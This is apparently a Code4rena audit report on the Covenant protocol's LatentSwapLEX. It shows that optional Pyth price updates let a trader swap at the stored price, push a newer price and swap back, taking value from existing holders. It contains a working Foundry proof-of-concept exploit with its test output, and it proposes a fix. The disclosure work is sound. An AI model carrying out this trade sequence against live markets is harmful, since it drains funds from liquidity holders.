<!-- box: Title -->

# Optional Pyth update in `LatentSwapLEX.swap` lets traders trade around a newer price, taking value from holders

<!-- box: Asset / component -->
**Asset / component:** `LatentSwapLEX` (`src/lex/latentswap/LatentSwapLEX.sol:366-378`, `:543-552`) and the Pyth adapter (`src/curators/oracles/pyth/PythOracle.sol:52-57`), code-423n4/2025-10-covenant at commit d5ebe44.

<!-- box: Severity claimed -->
**Severity claimed:** Medium — value leaks from holders under one external condition (a newer Pyth price while the stored one is inside `maxStaleness`), Code4rena's Medium row: "leak value with a hypothetical attack path with stated assumptions, but external requirements".

<!-- box: Impact category -->
**Impact category:** Value leak from existing holders

<!-- box: Summary -->
## Summary
Covenant pushes a Pyth update only when the caller attaches one, and otherwise prices on the stored Pyth price while it is younger than `maxStaleness`. A trader holding a newer price swaps at the stored price, pushes the newer one, and swaps back, profiting at the existing holder's expense.

<!-- box: Vulnerability details -->
## Vulnerability details
`swap` calls the update helper first (`LatentSwapLEX.sol:378`), which does nothing when `data` is empty:

```solidity
// src/lex/latentswap/LatentSwapLEX.sol:543-552
function _updateOraclePrice(MarketParams calldata marketParams, bytes calldata data) internal {
    // send data package and msgValue to Oracle, if data was sent
    if (data.length > 0)                                   // <- no data: no update, stored price is used
        IPriceOracle(marketParams.curator).updatePriceFeeds{value: msg.value}(
            marketParams.baseToken,
            marketParams.quoteToken,
            data
        );
    else if (msg.value > 0) revert LSErrors.E_LEX_Overdeposit();
}
```

The price then comes from `getQuote` (`LatentSwapLogic.sol:1171`), which accepts the stored price unless it is older than `maxStaleness`:

```solidity
// lib/euler-price-oracle/src/adapter/pyth/PythOracle.sol:115-121
function _fetchPriceStruct() internal view returns (PythStructs.Price memory) {
    PythStructs.Price memory p = IPyth(pyth).getPriceUnsafe(feedId);

    if (p.publishTime < block.timestamp) {
        // Verify that the price is not too stale
        uint256 staleness = block.timestamp - p.publishTime;
        if (staleness > maxStaleness) revert Errors.PriceOracle_InvalidAnswer();   // <- any stored price younger than maxStaleness (at most 15 minutes) is used
```

Pyth stores any update newer than its stored one (`IPyth.sol:81-82`: "Prices will be updated if they are more recent than the current stored prices."). So the caller decides which side of a price update each trade lands on.

Steps, as in the test (one block, no time passing):
1. The stored Pyth price is 2000 and 5 minutes old; `maxStaleness` is 15 minutes. A newer signed price of 2020 exists ((2020 − 2000) / 2000 = 1%).
2. The trader swaps 50 WETH for leverage tokens at 2000 (`Covenant.swap`, no update data).
3. The trader calls `Covenant.updateState` with the 2020 update.
4. The trader swaps all leverage tokens back to WETH at 2020.

<!-- box: Impact -->
## Impact
The existing holder pays the trader. In the test she minted with 100 WETH. If the newer price is simply pushed, she redeems for 100 WETH; after the trader's round trip she redeems 99.966237754852617953 WETH. Her loss, 100000000000000000000 − 99966237754852617953 = 33762245147382047 wei, equals the trader's profit exactly: 337 ppm of her position per 1% price step, and 675 ppm on the trader's 50 WETH, net of the 30 bps swap fee (`LatentSwapLEX.sol:54`). `test_roundTripWithoutPriceMoveLoses` asserts the same round trip with no price change ends at a loss (its run is not in the log below).

Preconditions: a Pyth-priced market (the README's setup for volatile assets) and a newer price that differs from a stored one still inside `maxStaleness`. The README's "Oracle Misbehaviours" note accepts oracle lags; here the lag is chosen by a caller who already holds the update, and the gain is taken from holders.

<!-- box: Proof of concept -->
## Proof of concept
`MockPyth` stands in for the Pyth contract: like the real `updatePriceFeeds` (`IPyth.sol:81-82`) it stores a price only if newer and charges a fee (1 wei); it decodes a plain `PythStructs.Price` in place of a signed message, so the test assumes the trader holds a signed newer update, which `PythOracle.updatePriceFeeds` (`PythOracle.sol:52-57`) lets any caller push. `MockAggregator` stands in for a Chainlink feed and is unused by this market. `TestToken` is a plain 18-decimal ERC20 for WETH and USDC. All protocol contracts are real.

Put both files in `test/poc/` and run:

```
forge test --match-path test/poc/PythStoredPriceArb.t.sol --match-test test_tradeAtStoredPythPriceThenPushNewer -vv
```

Output:

```
Ran 1 test for test/poc/PythStoredPriceArb.t.sol:PythStoredPriceArbTest
[PASS] test_tradeAtStoredPythPriceThenPushNewer() (gas: 1152248)
Logs:
  eve profit (wei WETH): 33762245147382047
  alice exit without attack: 100000000000000000000
  alice exit with attack: 99966237754852617953
  alice loss (wei WETH): 33762245147382047

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 6.67ms (1.13ms CPU time)

Ran 1 test suite in 12.08ms (6.67ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

`test/poc/PythStoredPriceArb.t.sol`:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "./CovenantPythSetup.sol";

/// The pull-oracle update is optional per action, so a trader can act on the stored (older)
/// Pyth price and push the newer signed price afterwards, in the same block.
contract PythStoredPriceArbTest is CovenantPythSetup {
    MarketId id;
    MarketParams p;

    function setUp() public {
        _deployCore(30); // 0.30% swap fee
        curator.govSetConfig(address(weth), address(usd), address(pythOracle));
        _pushPyth(2000e8, block.timestamp);
        p = _params();
        id = cov.createMarket(p, "");
        _fund(alice, 1_000e18);
        _fund(eve, 1_000e18);
        _mint(alice, id, p, 100e18);
        // 2 hours of normal life: keepers push prices, ETWAP builds up
        for (uint256 i = 1; i <= 12; i++) {
            vm.warp(block.timestamp + 10 minutes);
            _pushPyth(2000e8, block.timestamp);
            cov.updateState(id, p, "", 0);
        }
        // the stored Pyth price is 5 minutes old (well within maxStaleness = 15 min)
        vm.warp(block.timestamp + 5 minutes);
    }

    function _attack(bytes memory newPrice) internal returns (uint256 baseBefore, uint256 baseAfter) {
        (ERC20 aTok,) = _synths(id);
        baseBefore = weth.balanceOf(eve);
        uint256 spend = 50e18;
        // leg 1: buy aTokens (leveraged long) with base at the STORED price (no update data)
        vm.startPrank(eve);
        uint256 aOut = cov.swap(_swapP(id, p, AssetType.BASE, AssetType.LEVERAGE, eve, spend, "", 0));
        // leg 2: push the newer signed Pyth price (anyone can) through the protocol
        cov.updateState{value: 1}(id, p, newPrice, 1);
        // leg 3: sell the aTokens back for base at the NEW price
        cov.swap(_swapP(id, p, AssetType.LEVERAGE, AssetType.BASE, eve, aOut, "", 0));
        vm.stopPrank();
        assertEq(aTok.balanceOf(eve), 0);
        baseAfter = weth.balanceOf(eve);
    }

    function test_tradeAtStoredPythPriceThenPushNewer() public {
        // A newer signed Pyth price (+1%) exists off-chain, published 1s ago.
        bytes memory newPrice = _pythData(2020e8, block.timestamp - 1);

        // Scenario A: no attacker, someone just pushes the new price; Alice then exits fully.
        uint256 snap = vm.snapshot();
        cov.updateState{value: 1}(id, p, newPrice, 1);
        (ERC20 aTok, ERC20 zTok) = _synths(id);
        uint256 aliceA = _redeem(alice, id, p, aTok.balanceOf(alice), zTok.balanceOf(alice));
        vm.revertTo(snap);

        // Scenario B: Eve buys aTokens at the stored price, updates, sells. Then Alice exits fully.
        (uint256 b0, uint256 b1) = _attack(newPrice);
        uint256 aliceB = _redeem(alice, id, p, aTok.balanceOf(alice), zTok.balanceOf(alice));

        uint256 eveProfit = b1 - b0;
        emit log_named_uint("eve profit (wei WETH)", eveProfit);
        emit log_named_uint("alice exit without attack", aliceA);
        emit log_named_uint("alice exit with attack", aliceB);
        emit log_named_uint("alice loss (wei WETH)", aliceA - aliceB);

        assertGt(b1, b0, "attacker ends with more base than she put in");
        assertGt(eveProfit, 0.03e18, "profit above 0.03 WETH on a 50 WETH round trip despite 0.3% swap fee each leg");
        assertEq(aliceA - aliceB, eveProfit, "attacker profit is paid by the existing holder");
        // alice (existing LP, 100 WETH) loses exactly what eve gains
        assertEq(aliceA, 100e18, "without the attack alice exits with her full 100 WETH");
        assertEq(eveProfit, 33762245147382047, "eve gains 0.033762245147382047 WETH");
        assertEq(aliceA - aliceB, 33762245147382047, "alice loses 0.033762245147382047 WETH");
        assertEq((aliceA - aliceB) * 1_000_000 / 100e18, 337, "loss = 337 ppm (0.0337%) of alice's 100 WETH position per 1% price step");
        assertEq(eveProfit * 1_000_000 / 50e18, 675, "profit = 675 ppm (0.0675%) of eve's 50 WETH round trip");
    }

    function test_roundTripWithoutPriceMoveLoses() public {
        // same round trip with no newer price: attacker loses fees -> profit above comes only from the stale price
        bytes memory samePrice = _pythData(2000e8, block.timestamp - 1);
        (uint256 b0, uint256 b1) = _attack(samePrice);
        assertLt(b1, b0);
    }
}
```

`test/poc/CovenantPythSetup.sol`:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/token/ERC20/ERC20.sol";
import {IPyth} from "@pyth/IPyth.sol";
import {PythStructs} from "@pyth/PythStructs.sol";
import {AggregatorV3Interface} from "@euler-price-oracle/adapter/chainlink/AggregatorV3Interface.sol";

import {Covenant} from "src/Covenant.sol";
import {MarketId, MarketParams, MarketState, MintParams, RedeemParams, SwapParams, AssetType, SynthTokens, TokenPrices} from "src/interfaces/ICovenant.sol";
import {CovenantCurator} from "src/curators/CovenantCurator.sol";
import {ChainlinkOracle} from "src/curators/oracles/chainlink/ChainlinkOracle.sol";
import {PythOracle} from "src/curators/oracles/pyth/PythOracle.sol";
import {CrossAdapter} from "src/curators/oracles/CrossAdapter.sol";
import {LatentSwapLEX} from "src/lex/latentswap/LatentSwapLEX.sol";
import {LexConfig, LexState} from "src/lex/latentswap/interfaces/ILatentSwapLEX.sol";
import {FixedPoint} from "src/lex/latentswap/libraries/FixedPoint.sol";
import {LatentSwapLib} from "src/periphery/libraries/LatentSwapLib.sol";

/// Plain 18/6-decimal ERC20 used as base / quote asset (stand-in for WETH / USDC).
contract TestToken is ERC20 {
    uint8 internal _d;
    constructor(string memory n, string memory s, uint8 d) ERC20(n, s) { _d = d; }
    function decimals() public view override returns (uint8) { return _d; }
    function mint(address to, uint256 a) external { _mint(to, a); }
}

/// Mock of the EXTERNAL Chainlink aggregator (dependency, not protocol code).
contract MockAggregator is AggregatorV3Interface {
    uint8 public override decimals = 8;
    int256 public answer;
    uint256 public updatedAt;
    function set(int256 a, uint256 t) external { answer = a; updatedAt = t; }
    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80) {
        return (1, answer, updatedAt, updatedAt, 1);
    }
}

/// Mock of the EXTERNAL Pyth contract (dependency, not protocol code).
/// Behaves like real Pyth for what matters here: anyone may push a signed update
/// (here: abi-encoded Price) for a fee; an update is stored only if it is newer
/// than the stored one; getPriceUnsafe returns the stored price.
contract MockPyth is IPyth {
    PythStructs.Price internal _p;
    uint256 public feePerUpdate = 1 wei;
    function getValidTimePeriod() external pure returns (uint) { return 60; }
    function getPriceUnsafe(bytes32) external view returns (PythStructs.Price memory) { return _p; }
    function getPrice(bytes32) external view returns (PythStructs.Price memory) { return _p; }
    function getPriceNoOlderThan(bytes32, uint256) external view returns (PythStructs.Price memory) { return _p; }
    function getEmaPriceUnsafe(bytes32) external view returns (PythStructs.Price memory) { return _p; }
    function getEmaPrice(bytes32) external view returns (PythStructs.Price memory) { return _p; }
    function getEmaPriceNoOlderThan(bytes32, uint256) external view returns (PythStructs.Price memory) { return _p; }
    function updatePriceFeeds(bytes[] calldata data) external payable {
        require(msg.value == feePerUpdate * data.length, "fee");
        for (uint256 i; i < data.length; i++) {
            PythStructs.Price memory q = abi.decode(data[i], (PythStructs.Price));
            if (q.publishTime > _p.publishTime) _p = q;
        }
    }
    function updatePriceFeedsIfNecessary(bytes[] calldata, bytes32[] calldata, uint64[] calldata) external payable {}
    function getUpdateFee(bytes[] calldata data) external view returns (uint256) { return feePerUpdate * data.length; }
    function parsePriceFeedUpdates(bytes[] calldata, bytes32[] calldata, uint64, uint64)
        external payable returns (PythStructs.PriceFeed[] memory) { return new PythStructs.PriceFeed[](0); }
}

abstract contract CovenantPythSetup is Test {
    // LEX parameters copied from the contest's own PoC template (test/poc/C4PoC.t.sol)
    uint160 internal constant P_MAX = uint160((1095445 * FixedPoint.Q96) / 1000000);
    uint160 internal constant P_MIN = uint160(FixedPoint.Q192 / P_MAX);
    uint32 internal constant DURATION = 30 days;
    int64 internal constant LN_RATE_BIAS = 5012540000000000;
    bytes32 internal constant FEED = bytes32(uint256(196));

    address internal gov = address(this);
    address internal alice = makeAddr("alice"); // honest user
    address internal bob = makeAddr("bob"); // honest user
    address internal eve = makeAddr("eve"); // attacker (ordinary user)

    Covenant internal cov;
    LatentSwapLEX internal lex;
    CovenantCurator internal curator;
    TestToken internal weth;
    TestToken internal usd;
    MockAggregator internal agg;
    ChainlinkOracle internal clOracle;
    MockPyth internal pyth;
    PythOracle internal pythOracle;

    function _deployCore(uint8 swapFee) internal {
        vm.warp(1_700_000_000);
        weth = new TestToken("Wrapped Ether", "WETH", 18);
        usd = new TestToken("USD Coin", "USDC", 18);
        cov = new Covenant(gov);
        uint160 limH = LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9500);
        uint160 limMax = LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9999);
        lex = new LatentSwapLEX(gov, address(cov), P_MAX, P_MIN, limH, limMax, LN_RATE_BIAS, DURATION, swapFee);
        cov.setEnabledLEX(address(lex), true);
        curator = new CovenantCurator(gov);
        cov.setEnabledCurator(address(curator), true);
        agg = new MockAggregator();
        agg.set(2000e8, block.timestamp);
        clOracle = new ChainlinkOracle(address(weth), address(usd), address(agg), 1 hours);
        pyth = new MockPyth();
        pythOracle = new PythOracle(address(pyth), address(weth), address(usd), FEED, 15 minutes, 100);
    }

    function _params() internal view returns (MarketParams memory) {
        return MarketParams({baseToken: address(weth), quoteToken: address(usd), curator: address(curator), lex: address(lex)});
    }

    function _pythData(int64 px, uint256 t) internal pure returns (bytes memory) {
        bytes[] memory arr = new bytes[](1);
        arr[0] = abi.encode(PythStructs.Price({price: px, conf: 0, expo: -8, publishTime: t}));
        return abi.encode(arr);
    }

    function _pushPyth(int64 px, uint256 t) internal {
        bytes[] memory arr = new bytes[](1);
        arr[0] = abi.encode(PythStructs.Price({price: px, conf: 0, expo: -8, publishTime: t}));
        pyth.updatePriceFeeds{value: 1}(arr);
    }

    function _fund(address who, uint256 amt) internal {
        weth.mint(who, amt);
        vm.prank(who);
        weth.approve(address(cov), type(uint256).max);
        vm.deal(who, 1 ether);
    }

    function _mint(address who, MarketId id, MarketParams memory p, uint256 amt) internal returns (uint256 a, uint256 z) {
        vm.prank(who);
        (a, z) = cov.mint(MintParams({marketId: id, marketParams: p, baseAmountIn: amt, to: who,
            minATokenAmountOut: 0, minZTokenAmountOut: 0, data: "", msgValue: 0}));
    }

    function _redeem(address who, MarketId id, MarketParams memory p, uint256 a, uint256 z) internal returns (uint256 out) {
        vm.prank(who);
        out = cov.redeem(RedeemParams({marketId: id, marketParams: p, aTokenAmountIn: a, zTokenAmountIn: z,
            to: who, minAmountOut: 0, data: "", msgValue: 0}));
    }

    function _swapP(MarketId id, MarketParams memory p, AssetType i, AssetType o, address to, uint256 amt, bytes memory data, uint256 v)
        internal pure returns (SwapParams memory)
    {
        return SwapParams({marketId: id, marketParams: p, assetIn: i, assetOut: o, to: to, amountSpecified: amt,
            amountLimit: 0, isExactIn: true, data: data, msgValue: v});
    }

    function _synths(MarketId id) internal view returns (ERC20 a, ERC20 z) {
        SynthTokens memory s = lex.getSynthTokens(id);
        a = ERC20(s.aToken);
        z = ERC20(s.zToken);
    }
}
```

<!-- box: Recommended fix -->
## Recommended fix
The Euler adapter tells integrators to push the Pyth update before each quote (`lib/euler-price-oracle/src/adapter/pyth/PythOracle.sol:13-15`). Smallest change, untested: cap staleness at the adapter's one-minute `MAX_AHEADNESS` (`:18`). It narrows the window from 15 minutes to 1 minute; closing it needs every pricing action to carry the current update.

```diff
 // src/curators/oracles/pyth/PythOracle.sol
     constructor(
         address _pyth,
         address _base,
         address _quote,
         bytes32 _feedId,
         uint256 _maxStaleness,
         uint256 _maxConfWidth
-    ) EulerPythOracle(_pyth, _base, _quote, _feedId, _maxStaleness, _maxConfWidth) {}
+    ) EulerPythOracle(_pyth, _base, _quote, _feedId, _maxStaleness, _maxConfWidth) {
+        // a pull feed must be pushed with the action that prices on it
+        if (_maxStaleness > MAX_AHEADNESS) revert Errors.PriceOracle_InvalidConfiguration();
+    }
```

<!-- box: References -->
## References
- `src/lex/latentswap/LatentSwapLEX.sol:54`, `:366-378`, `:543-552`
- `src/lex/latentswap/libraries/LatentSwapLogic.sol:1171`
- `src/curators/oracles/pyth/PythOracle.sol:52-57`
- `lib/euler-price-oracle/src/adapter/pyth/PythOracle.sol:13-15`, `:18`, `:115-121`
- `lib/euler-price-oracle/lib/pyth-sdk-solidity/IPyth.sol:81-82`
- Contest README, "Publicly known issues": "Arbitrage Opportunities" and "Oracle Misbehaviours"
